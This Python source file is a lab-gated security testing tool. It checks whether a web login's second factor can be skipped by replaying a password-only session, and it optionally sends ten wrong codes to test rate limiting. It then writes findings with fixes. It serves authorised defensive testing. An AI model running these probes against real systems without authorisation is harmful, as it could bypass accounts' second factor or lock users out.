"""[EXPLOIT: lab-only] mfa-step-prover — is the second login step enforced by
the server, or only by the page flow? (CWE-287, CWE-307)

Gate (core/lab_gate.py, before the first request): env LAB=1; a
non-loopback target also needs LAB_REMOTE_ACK=<written authorisation>.
Use your OWN test account only.

Give it two captured GET requests for the same private page:
  --full : the session after password AND second factor
  --half : the session after the password only, second factor not entered
The page must open with --full and must not open without any session;
otherwise there is nothing to compare and no claim is made. If --half gets
the same private page, twice, the second step can be skipped (L3).

Optional: --code-request FILE --code-field NAME sends ten wrong codes and
watches whether the server starts refusing. Ten accepted attempts without
any reaction are a reproduced lead (L2), not proof of a brute force. This
can lock the test account.

Exit: 0 report written; 2 refused / input error.
"""
from __future__ import annotations

import argparse
import json
import secrets
import sys
import urllib.parse
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[1] / "core"))
from findings import make_finding, write_findings  # noqa: E402
from http_probe import Probe, parse_raw_request, same_page  # noqa: E402
import lab_gate  # noqa: E402

TOOL = "mfa-step-prover"
SCHEMA = "secai.mfa-step-prover/1"
WRONG_CODES = 10
BUDGET = 5 + WRONG_CODES
SESSION_HEADERS = ("cookie", "authorization")


def _session(req: dict) -> tuple:
    return tuple(sorted((k.lower(), v) for k, v in req["headers"].items() if k.lower() in SESSION_HEADERS))


def with_code(req: dict, field: str, code: str) -> "bytes | None":
    """Body with the code field replaced; None when the field is not there."""
    text = req["body"].decode("utf-8", "replace")
    try:
        doc = json.loads(text)
        if isinstance(doc, dict) and field in doc:
            return json.dumps({**doc, field: code}).encode()
    except json.JSONDecodeError:
        pass
    pairs = urllib.parse.parse_qsl(text, keep_blank_values=True)
    if any(k == field for k, _ in pairs):
        return urllib.parse.urlencode([(k, code if k == field else v) for k, v in pairs]).encode()
    return None


def audit(url: str, obs: dict) -> tuple[list[dict], dict]:
    """Pure: {full_ok, public, skipped, evidence, codes: {sent, limited_after}|None} -> (rows, meta)."""
    codes = obs.get("codes")
    meta = {"url": url, "schema": SCHEMA, "step_skipped": obs["skipped"],
            "wrong_codes_sent": codes["sent"] if codes else 0,
            "limited_after": codes["limited_after"] if codes else None}
    common = {"tool": TOOL, "target_url": url, "lab_only": True}
    rows = []
    if obs["skipped"]:
        rows.append(make_finding(
            **common, title=f"Second factor can be skipped on {url}", severity="high", cwe="CWE-287",
            description="The session that only passed the password step received the same private page as the "
                        "fully authenticated session, twice. Without a session the page is refused.",
            recommendation="Keep the login state on the server and give the password-only session no access to "
                           "anything except the second step. Issue a new session after the second factor.",
            request=obs["evidence"]["request"], response=obs["evidence"]["body"][:300],
            poc=obs["evidence"]["request"], evidence_kind="differential", status="confirmed", verdict=3,
            confidence=1.0, extra={"category": "PROVEN", "safety_class": "active-probe"}))
    else:
        why = ("The page did not open with the full session, so nothing can be compared." if not obs["full_ok"] else
               "The page also opens without any session: it is public." if obs["public"] else
               "The password-only session was refused, as it should be.")
        rows.append(make_finding(
            **common, title=f"No second-factor bypass shown on {url}", severity="info", description=why,
            evidence_kind="request-response", finding_class="posture", verdict=0, confidence=1.0,
            status="confirmed" if obs["full_ok"] else "unconfirmed",
            extra={"category": "CLEAR" if obs["full_ok"] else "MISC"}))
    if codes and codes["limited_after"] is None and codes["sent"] == WRONG_CODES:
        rows.append(make_finding(
            **common, title=f"No limit seen after {WRONG_CODES} wrong second-factor codes on {codes['url']}",
            severity="medium", cwe="CWE-307",
            description=f"{WRONG_CODES} wrong codes in a row were answered the same way. A limit may exist higher "
                        "up or outside this response, so this is a lead.",
            recommendation="Limit attempts per account and per login, end the login after a few failures, and "
                           "make codes valid once and briefly.",
            request=codes["request"], response=codes["response"], evidence_kind="request-response",
            status="confirmed", verdict=2, confidence=0.6,
            extra={"category": "LEAD", "safety_class": "active-probe"}))
    return rows, meta


def main(argv: "list[str] | None" = None) -> int:
    ap = argparse.ArgumentParser(description="[EXPLOIT: lab-only] mfa-step-prover: can a password-only session "
                                             "use the account? Requires env LAB=1.")
    ap.add_argument("--full", required=True, help="raw GET request with the fully authenticated session")
    ap.add_argument("--half", required=True, help="the same request with the password-only session")
    ap.add_argument("--scheme", choices=["https", "http"], default="https")
    ap.add_argument("--code-request", help="raw request that submits a second-factor code")
    ap.add_argument("--code-field", default="code", help="name of the code field (default: code)")
    ap.add_argument("--out", default="mfa_step_prover.json")
    args = ap.parse_args(argv)

    def bad(msg: str) -> int:
        print(f"[{TOOL}] input error: {msg}", file=sys.stderr)
        return 2
    try:
        full, half, code_req = (parse_raw_request(Path(p).read_text(encoding="utf-8", errors="replace"), args.scheme)
                                if p else None for p in (args.full, args.half, args.code_request))
    except (OSError, ValueError) as exc:
        return bad(str(exc))
    for r in (full, half, code_req):
        if r:
            refused, gate = lab_gate.check(r["url"], TOOL)
            if refused is not None:
                return refused
    if full["method"] != "GET" or half["method"] != "GET" or full["url"] != half["url"]:
        return bad("--full and --half must be GET requests for the same URL")
    if not _session(full) or not _session(half):
        return bad("both requests need a Cookie or Authorization header")
    if _session(full) == _session(half):
        return bad("--full and --half carry the same session")
    if code_req and with_code(code_req, args.code_field, "0") is None:
        return bad(f"field {args.code_field!r} is not in the body of --code-request")
    probe = Probe(BUDGET, user_agent="secai-mfa-lab")
    url = full["url"]
    good = probe.send(url, headers=full["headers"])
    anon = probe.send(url, headers={k: v for k, v in full["headers"].items() if k.lower() not in SESSION_HEADERS})
    obs = {"full_ok": good["status"] is not None and 200 <= good["status"] < 300,
           "public": same_page(good, anon), "skipped": False, "evidence": None, "codes": None}
    if obs["full_ok"] and not obs["public"] and anon["status"] is not None:
        first = probe.send(url, headers=half["headers"])
        if same_page(good, first) and same_page(good, probe.send(url, headers=half["headers"])):
            obs["skipped"], obs["evidence"] = True, first
    if code_req:
        first, sent, limited = None, 0, None
        for _ in range(WRONG_CODES):
            r = probe.send(code_req["url"], code_req["method"], code_req["headers"],
                           with_code(code_req, args.code_field, f"{secrets.randbelow(10**6):06d}"))
            sent += 1
            first = first or r
            if r["status"] is None or r["status"] in (423, 429) or not same_page(first, r):
                limited = sent
                break
        obs["codes"] = {"sent": sent, "limited_after": limited, "url": code_req["url"],
                        "request": first["request"], "response": f"HTTP {first['status']}\n{first['body'][:200]}"}
    rows, meta = audit(url, obs)
    meta.update(gate)
    meta.update({"requests": probe.sent, "safety_class": "active-probe", "tier": "exploit-lab", "lab_only": True})
    write_findings(args.out, rows, meta)
    print(f"{TOOL}: step_skipped={meta['step_skipped']} ({probe.sent} requests) -> {args.out}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
